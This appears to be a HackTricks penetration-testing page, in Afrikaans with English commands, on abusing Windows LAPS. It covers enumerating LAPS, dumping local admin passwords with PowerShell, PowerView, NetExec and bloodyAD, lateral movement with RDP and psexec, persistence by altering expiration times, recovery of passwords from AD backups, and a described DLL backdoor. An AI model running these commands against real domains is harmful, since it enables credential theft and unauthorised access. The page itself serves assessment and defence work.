# LAPS

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Basiese inligting

Daar is tans **2 LAPS-geure** wat jy tydens ’n assessering kan teëkom:

- **Verouderde Microsoft LAPS**: stoor die plaaslike administrateurwagwoord in **`ms-Mcs-AdmPwd`** en die vervaltyd in **`ms-Mcs-AdmPwdExpirationTime`**.
- **Windows LAPS** (ingebou in Windows sedert die opdaterings van April 2023): kan steeds die verouderde modus naboots, maar gebruik in die inheemse modus **`msLAPS-*`** -eienskappe, ondersteun **wagwoordenkripsie**, **wagwoordgeskiedenis**, en **DSRM-wagwoordrugsteun** vir domeinbeheerders.

LAPS is ontwerp om **plaaslike administrateurwagwoorde** te bestuur en hulle **uniek, lukraak gegenereer en gereeld verander** te hou op rekenaars wat aan ’n domein gekoppel is. As jy daardie eienskappe kan lees, kan jy gewoonlik na die betrokke gasheer **oorskakel as die plaaslike administrateur** . In baie omgewings is dit nie net belangrik om die wagwoord self te lees nie, maar ook om uit te vind **aan wie toegang** tot die wagwoordeienskappe gedelegeer is.

### <span class="translation-source-anchor" id="legacy-microsoft-laps-attributes"></span>Verouderde Microsoft LAPS-eienskappe

In die rekenaarobjekte van die domein lei die implementering van verouderde Microsoft LAPS tot die byvoeging van twee eienskappe:<sup>[[1]](#references)</sup>

- **`ms-Mcs-AdmPwd`**: **administrateurwagwoord in gewone teks**
- **`ms-Mcs-AdmPwdExpirationTime`**: **wagwoordvervaltyd**

### <span class="translation-source-anchor" id="windows-laps-attributes"></span>Windows LAPS-eienskappe

Inheemse Windows LAPS voeg verskeie nuwe eienskappe by rekenaarobjekte:<sup>[[2]](#references)</sup>

- **`msLAPS-Password`**: wagwoordblob in gewone teks, gestoor as JSON wanneer enkripsie nie geaktiveer is nie
- **`msLAPS-PasswordExpirationTime`**: geskeduleerde vervaltyd
- **`msLAPS-EncryptedPassword`**: huidige geënkripteerde wagwoord
- **`msLAPS-EncryptedPasswordHistory`**: geënkripteerde wagwoordgeskiedenis
- **`msLAPS-EncryptedDSRMPassword`** / **`msLAPS-EncryptedDSRMPasswordHistory`**: geënkripteerde DSRM-wagwoorddata vir domeinbeheerders
- **`msLAPS-CurrentPasswordVersion`**: GUID-gebaseerde weergawe-opsporing wat deur nuwer logika vir terugrolopsporing gebruik word (Windows Server 2025-domeinskema)

Wanneer **`msLAPS-Password`** leesbaar is, is die waarde ’n JSON-objek wat die rekeningnaam, opdateringstyd en wagwoord in gewone teks bevat, byvoorbeeld:<sup>[[2]](#references)</sup>

```json
{"n":"Administrator","t":"1d8161b41c41cde","p":"A6a3#7%..."}
```

### <span class="translation-source-anchor" id="check-if-activated"></span>Kontroleer of dit geaktiveer is

```bash
# Legacy Microsoft LAPS policy
reg query "HKLM\Software\Policies\Microsoft Services\AdmPwd" /v AdmPwdEnabled

dir "C:\Program Files\LAPS\CSE"
# Check if that folder exists and contains AdmPwd.dll

# Native Windows LAPS binaries / PowerShell module
Get-Command *Laps*
dir "$env:windir\System32\LAPS"

# Find GPOs that have "LAPS" or some other descriptive term in the name
Get-DomainGPO | ? { $_.DisplayName -like "*laps*" } | select DisplayName, Name, GPCFileSysPath | fl

# Legacy Microsoft LAPS-enabled computers (any Domain User can usually read the expiration attribute)
Get-DomainObject -SearchBase "LDAP://DC=sub,DC=domain,DC=local" |
  ? { $_."ms-mcs-admpwdexpirationtime" -ne $null } |
  select DnsHostname

# Native Windows LAPS-enabled computers
Get-DomainObject -LDAPFilter '(|(msLAPS-PasswordExpirationTime=*)(msLAPS-EncryptedPassword=*)(msLAPS-Password=*))' |
  select DnsHostname
```

## <span class="translation-source-anchor" id="laps-password-access"></span>Toegang tot LAPS-wagwoorde

Jy kan **die rou LAPS-beleid aflaai** vanaf `\\dc\SysVol\domain\Policies\{4A8A4E8E-929F-401A-95BD-A7D40E0976C8}\Machine\Registry.pol` en dan **`Parse-PolFile`** van die [**GPRegistryPolicyParser**](https://github.com/PowerShell/GPRegistryPolicyParser)-pakket gebruik om hierdie lêer na ’n mensleesbare formaat om te skakel.

### <span class="translation-source-anchor" id="legacy-microsoft-laps-powershell-cmdlets"></span>Verouderde Microsoft LAPS PowerShell-cmdlets

As die verouderde LAPS-module geïnstalleer is, is die volgende cmdlets gewoonlik beskikbaar:

```bash
Get-Command *AdmPwd*

CommandType     Name                                               Version    Source
-----------     ----                                               -------    ------
Cmdlet          Find-AdmPwdExtendedRights                          5.0.0.0    AdmPwd.PS
Cmdlet          Get-AdmPwdPassword                                 5.0.0.0    AdmPwd.PS
Cmdlet          Reset-AdmPwdPassword                               5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdAuditing                                 5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdComputerSelfPermission                   5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdReadPasswordPermission                   5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdResetPasswordPermission                  5.0.0.0    AdmPwd.PS
Cmdlet          Update-AdmPwdADSchema                              5.0.0.0    AdmPwd.PS

# List who can read the LAPS password of the given OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Read the password
Get-AdmPwdPassword -ComputerName wkstn-2 | fl
```

### Windows LAPS PowerShell-cmdlets

Inheemse Windows LAPS kom met ’n nuwe PowerShell-module en nuwe cmdlets:

```bash
Get-Command *Laps*

# Discover who has extended rights over the OU
Find-LapsADExtendedRights -Identity Workstations

# Read a password from AD
Get-LapsADPassword -Identity wkstn-2 -AsPlainText

# Include password history if encryption/history is enabled
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -IncludeHistory

# Query DSRM password from a DC object
Get-LapsADPassword -Identity dc01.contoso.local -AsPlainText

# Use alternate credentials for an authorized decryptor
$cred = Get-Credential CONTOSO\LAPSDecryptor
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -DecryptionCredential $cred
```

’n Paar operasionele besonderhede is hier belangrik:<sup>[[3]](#references)</sup>

- **`Get-LapsADPassword`** hanteer outomaties **verouderde LAPS**, **Windows LAPS in gewone teks** en **geënkripteerde Windows LAPS**.
- As die wagwoord geënkripteer is en jy dit kan **lees** , maar nie **dekripteer** nie, gee die cmdlet metadata terug soos **`Source`**, **`DecryptionStatus`**, en **`AuthorizedDecryptor`** , selfs wanneer dit nie die wagwoord in gewone teks kan teruggee nie.
- Met **geënkripteerde Windows LAPS** is **leestoestemming** en **dekripteertoestemming** **afsonderlike beheermaatreëls**. OU-/objekleestoegang beteken nie outomaties dat jy **`msLAPS-EncryptedPassword`** kan dekripteer nie.
- **Wagwoordgeskiedenis** is slegs beskikbaar wanneer **Windows LAPS-enkripsie** geaktiveer is.
- Op domeinbeheerders kan die teruggestuurde bron **`EncryptedDSRMPassword`** wees.

Dit is nuttig tydens ’n assessering, want die **`AuthorizedDecryptor`** -veld wys **vir watter gebruiker of groep die blob geënkripteer is**, wat ’n mislukte wagwoordlesing dikwels in ’n nuwe teiken vir voorregte-eskalasie omskep.

### PowerView / LDAP

**PowerView** kan ook gebruik word om uit te vind **wie die wagwoord kan lees en dit kan uitlees**:

```bash
# Legacy Microsoft LAPS: find principals with rights over the OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Legacy Microsoft LAPS: read the password directly from LDAP
Get-DomainObject -Identity wkstn-2 -Properties ms-Mcs-AdmPwd,ms-Mcs-AdmPwdExpirationTime

# Native Windows LAPS clear-text mode
Get-DomainObject -Identity wkstn-2 -Properties msLAPS-Password,msLAPS-PasswordExpirationTime
```

As **`msLAPS-Password`** leesbaar is, ontleed die teruggestuurde JSON en haal **`p`** vir die wagwoord en **`n`** vir die naam van die bestuurde plaaslike administrateurrekening uit.

```bash
# Extract both the password and the real managed account name
$laps = (Get-DomainObject -Identity wkstn-2 -Properties msLAPS-Password)."msLAPS-Password" | ConvertFrom-Json
$laps.n
$laps.p
```

Daardie **`n`** -veld is belangrik in nuwer ontplooiings, want **Windows LAPS se outomatiese rekeningbestuur** kan ’n **pasgemaakte rekening** teiken in plaas van die ingeboude **`Administrator`**, en nuwer **Windows 11 24H2 / Windows Server 2025** -stelsels kan selfs daardie rekeningnaam **willekeurig verander** .<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="linux--remote-tooling"></span>Linux / afstandnutsmiddels

Moderne nutsmiddels ondersteun sowel verouderde Microsoft LAPS as Windows LAPS.

```bash
# NetExec / CrackMapExec lineage: dump LAPS values over LDAP
nxc ldap 10.10.10.10 -u user -p password -M laps

# Filter to a subset of computers
nxc ldap 10.10.10.10 -u user -p password -M laps -o COMPUTER='WKSTN-*'

# Use read LAPS access to authenticate to hosts at scale
nxc smb 10.10.10.0/24 -u user-can-read-laps -p 'Passw0rd!' --laps

# If the local admin name is not Administrator
nxc smb 10.10.10.0/24 -u user-can-read-laps -p 'Passw0rd!' --laps customadmin

# Legacy Microsoft LAPS with bloodyAD
bloodyAD --host 10.10.10.10 -d contoso.local -u user -p 'Passw0rd!' \
  get search --filter '(ms-mcs-admpwdexpirationtime=*)' \
  --attr ms-mcs-admpwd,ms-mcs-admpwdexpirationtime
```

Notes:

- Onlangse **NetExec** -weergawes ondersteun **`ms-Mcs-AdmPwd`**, **`msLAPS-Password`** en **`msLAPS-EncryptedPassword`**.
- **`pyLAPS`** is steeds nuttig vir **verouderde Microsoft LAPS** vanaf Linux, maar teiken slegs **`ms-Mcs-AdmPwd`**.
- Nuwer kruisplatformnutsgoed soos **`LAPS4LINUX`**, nutsgoed gebaseer op **`dpapi-ng`**, en onlangse **NetExec** -werkvloeie kan ook **inheemse Windows LAPS** vanaf nie-Windows-gashere hanteer.
- As die omgewing **geënkripteerde Windows LAPS** gebruik, is ’n eenvoudige LDAP-leesbewerking nie genoeg nie; jy moet ook ’n **gemagtigde dekripteerder** wees (of oor ekwivalente dekripteringsmateriaal beskik, soos ’n vanlyn domein-DPAPI-NG-wortelsleutelmateriaal).<sup>[[5]](#references)</sup>
- Op **Windows 11 24H2 / Windows Server 2025** moet jy nie aanneem dat die bestuurde plaaslike admin altyd **`Administrator`** is nie. Outomatiese rekeningbestuur kan ’n pasgemaakte rekening skep en die naam daarvan opsioneel lukraak verander; bepaal dus eers die rekeningnaam via **`n`** / **`Account`** voordat jy **`--laps`** op groot skaal gebruik.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="directory-synchronization-abuse"></span>Misbruik van gidsinchronisasie

As jy domeinvlakregte vir **gidsinchronisasie** het, eerder as direkte leestoegang tot elke rekenaarvoorwerp, kan LAPS steeds interessant wees.

Die kombinasie van **`DS-Replication-Get-Changes`** met **`DS-Replication-Get-Changes-In-Filtered-Set`** of **`DS-Replication-Get-Changes-All`** kan gebruik word om te sinkroniseer **vertroulike / RODC-gefilterde** kenmerke soos die ou **`ms-Mcs-AdmPwd`**. BloodHound modelleer dit as **`SyncLAPSPassword`**. Sien [DCSync](dcsync.md) vir agtergrond oor replikasieregte.

## LAPSToolkit

Die [LAPSToolkit](https://github.com/leoloobeek/LAPSToolkit) vergemaklik die opsomming van LAPS met verskeie funksies.<sup>[[6]](#references)</sup>\
Een daarvan is om **`ExtendedRights`** te ontleed vir **alle rekenaars waarop LAPS geaktiveer is.** Dit wys spesifiek **groepe** waaraan die reg gedelegeer is om **LAPS-wagwoorde te lees**, wat dikwels gebruikers in beskermde groepe is.\
’n **Rekening** wat ’n rekenaar by ’n domein **aangesluit het** , ontvang `All Extended Rights` oor daardie gasheer, en hierdie reg gee die **rekening** die vermoë om **wagwoorde te lees**. Opsomming kan ’n gebruikersrekening wys wat die LAPS-wagwoord op ’n gasheer kan lees. Dit kan ons help om **spesifieke AD-gebruikers te teiken** wat LAPS-wagwoorde kan lees.

```bash
# Get groups that can read passwords
Find-LAPSDelegatedGroups

OrgUnit                                           Delegated Groups
-------                                           ----------------
OU=Servers,DC=DOMAIN_NAME,DC=LOCAL                DOMAIN_NAME\Domain Admins
OU=Workstations,DC=DOMAIN_NAME,DC=LOCAL           DOMAIN_NAME\LAPS Admin

# Checks the rights on each computer with LAPS enabled for any groups
# with read access and users with "All Extended Rights"
Find-AdmPwdExtendedRights
ComputerName                Identity                    Reason
------------                --------                    ------
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\Domain Admins   Delegated
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\LAPS Admins     Delegated

# Get computers with LAPS enabled, expiration time and the password (if you have access)
Get-LAPSComputers
ComputerName                Password       Expiration
------------                --------       ----------
DC01.DOMAIN_NAME.LOCAL      j&gR+A(s976Rf% 12/10/2022 13:24:41
```

## <span class="translation-source-anchor" id="dumping-laps-passwords-with-netexec--crackmapexec"></span>Stort LAPS-wagwoorde met NetExec / CrackMapExec

As jy nie ’n interaktiewe PowerShell het nie, kan jy hierdie voorreg op afstand via LDAP misbruik:

```bash
# Legacy syntax still widely seen in writeups
crackmapexec ldap 10.10.10.10 -u user -p password --kdcHost 10.10.10.10 -M laps

# Current project name / syntax
nxc ldap 10.10.10.10 -u user -p password -M laps
```

Dit stort al die LAPS-geheime wat die gebruiker kan lees, sodat jy lateraal kan beweeg met ’n ander plaaslike administrateurwagwoord.

## <span class="translation-source-anchor" id="using-laps-password"></span>Gebruik van LAPS-wagwoord

```bash
xfreerdp /v:192.168.1.1:3389 /u:Administrator
Password: 2Z@Ae)7!{9#Cq

python psexec.py Administrator@web.example.com
Password: 2Z@Ae)7!{9#Cq
```

## <span class="translation-source-anchor" id="laps-persistence"></span>LAPS-volharding

### <span class="translation-source-anchor" id="expiration-date"></span>Vervaldatum

Sodra jy admin is, is dit moontlik om die **wagwoorde te verkry** en te **verhoed** dat ’n masjien sy **wagwoord** **opdateer** deur die **vervaldatum in die toekoms te stel**.

Verouderde Microsoft LAPS:

```bash
# Get expiration time
Get-DomainObject -Identity computer-21 -Properties ms-mcs-admpwdexpirationtime

# Change expiration time
## SYSTEM on the computer is needed
Set-DomainObject -Identity wkstn-2 -Set @{"ms-mcs-admpwdexpirationtime"="232609935231523081"}
```

Inheemse Windows LAPS gebruik eerder **`msLAPS-PasswordExpirationTime`** :

```bash
# Read the current expiration timestamp
Get-DomainObject -Identity wkstn-2 -Properties msLAPS-PasswordExpirationTime

# Push the expiration into the future
Set-DomainObject -Identity wkstn-2 -Set @{"msLAPS-PasswordExpirationTime"="133801632000000000"}
```

> [!WARNING]
> Die wagwoord sal steeds roteer as ’n **administrateur** **`Reset-AdmPwdPassword`** / **`Reset-LapsPassword`** gebruik, of as **Moenie toelaat dat die wagwoordvervaltyd langer is as wat die beleid vereis nie** geaktiveer is.

### <span class="translation-source-anchor" id="snapshot-rollback-caveat-on-newer-windows-laps"></span>Voorbehoud oor terugrol van momentopnames op nuwer Windows LAPS

Ou truuks met die terugrol van momentopnames / beelde is **minder betroubaar** teen onlangse **Windows LAPS** -ontplooiings. Op **Windows 11 24H2 / Windows Server 2025**, as die woudskema **`msLAPS-CurrentPasswordVersion`** (**Windows Server 2025-woudskema**) insluit, die kliënt vergelyk ’n plaaslik gekaste GUID met die waarde wat in AD gestoor is en **roteer die wagwoord onmiddellik** wanneer ’n terugrol ’n **inkonsekwente toestand** skep.

In die praktyk beteken dit dat volharding deur middel van momentopnames of pogings om ’n ouer, bekende plaaslike administrateurwagwoord te laat herleef, vinnig kan misluk eerder as om tot die volgende normale vervaldatum te hou.<sup>[[2]](#references)</sup>

Hierdie beskerming geld slegs vir **AD-gesteunde Windows LAPS** en hang steeds daarvan af of die teruggerolde masjien **weer by AD kan staaf**. As die masjien nie meer met AD kan kommunikeer nie, kan **wagwoordgeskiedenis** of **toegang tot AD-rugsteun** steeds help.

### <span class="translation-source-anchor" id="automatic-account-management-tamper-caveat"></span>Voorbehoud oor peuter met outomatiese rekeningbestuur

Wanneer **outomatiese rekeningbestuur** geaktiveer is, bestuur Windows LAPS die lewensiklus van die bestuurde plaaslike administrateurrekening. Onverwagte pogings om daardie rekening te hernoem, herkonfigureer of andersins mee te peuter, kan afgekeur word met **`STATUS_POLICY_CONTROLLED_ACCOUNT`** / **`ERROR_POLICY_CONTROLLED_ACCOUNT`**, dus is volharding wat afhanklik is van die ongemerkte wysiging van die bestuurde LAPS-rekening minder betroubaar op nuwer eindpunte.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="recovering-historical-passwords-from-ad-backups"></span>Herstel van historiese wagwoorde uit AD-rugsteun

Wanneer **Windows LAPS-enkripsie + wagwoordgeskiedenis** geaktiveer is, kan gemonteerde AD-rugsteun ’n bykomende bron van geheime word. As jy toegang tot ’n gemonteerde AD-momentopname het en **herstelmodus** gebruik, kan jy ouer gestoorde wagwoorde navraag doen sonder om met ’n lewendige DC te kommunikeer.<sup>[[3]](#references)</sup>

```bash
# Query a mounted AD snapshot on port 50000
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -Port 50000 -RecoveryMode

# Historical entries if history is enabled
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -IncludeHistory -Port 50000 -RecoveryMode
```

Dit is hoofsaaklik relevant tydens **diefstal van AD-rugsteun**, **misbruik van vanlyn forensiese ondersoeke** of **toegang tot rampherstelmedia**.

### <span class="translation-source-anchor" id="backdoor"></span>Agterdeur

Die oorspronklike bronkode vir verouderde Microsoft LAPS kan [hier](https://github.com/GreyCorbel/admpwd) gevind word; daarom is dit moontlik om ’n agterdeur in die kode te plaas (byvoorbeeld binne die `Get-AdmPwdPassword`-metode in `Main/AdmPwd.PS/Main.cs`) wat op een of ander manier **nuwe wagwoorde sal eksfiltreer of dit iewers sal stoor**.

Kompileer dan die nuwe `AdmPwd.PS.dll` en laai dit op na die masjien in `C:\Tools\admpwd\Main\AdmPwd.PS\bin\Debug\AdmPwd.PS.dll` (en verander die wysigingstyd).

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Inleiding tot Microsoft LAPS – Oplossing vir plaaslike administrateurwagwoorde](https://4sysops.com/archives/introduction-to-microsoft-laps-local-administrator-password-solution/)
- [2] [Windows LAPS-skema- en regte-uitbreidings vir Windows Server Active Directory](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-technical-reference)
- [3] [Kom aan die gang met Windows LAPS en Windows Server Active Directory](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory)
- [4] [Windows LAPS-rekeningbestuurmodusse](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-account-management-modes)
- [5] [LAPS 2.0-internals - XPN Infosec-blog](https://blog.xpnsec.com/lapsv2-internals/)
- [6] [LAPSToolkit - leoloobeek](https://github.com/leoloobeek/LAPSToolkit)

{{#include ../../banners/hacktricks-training.md}}
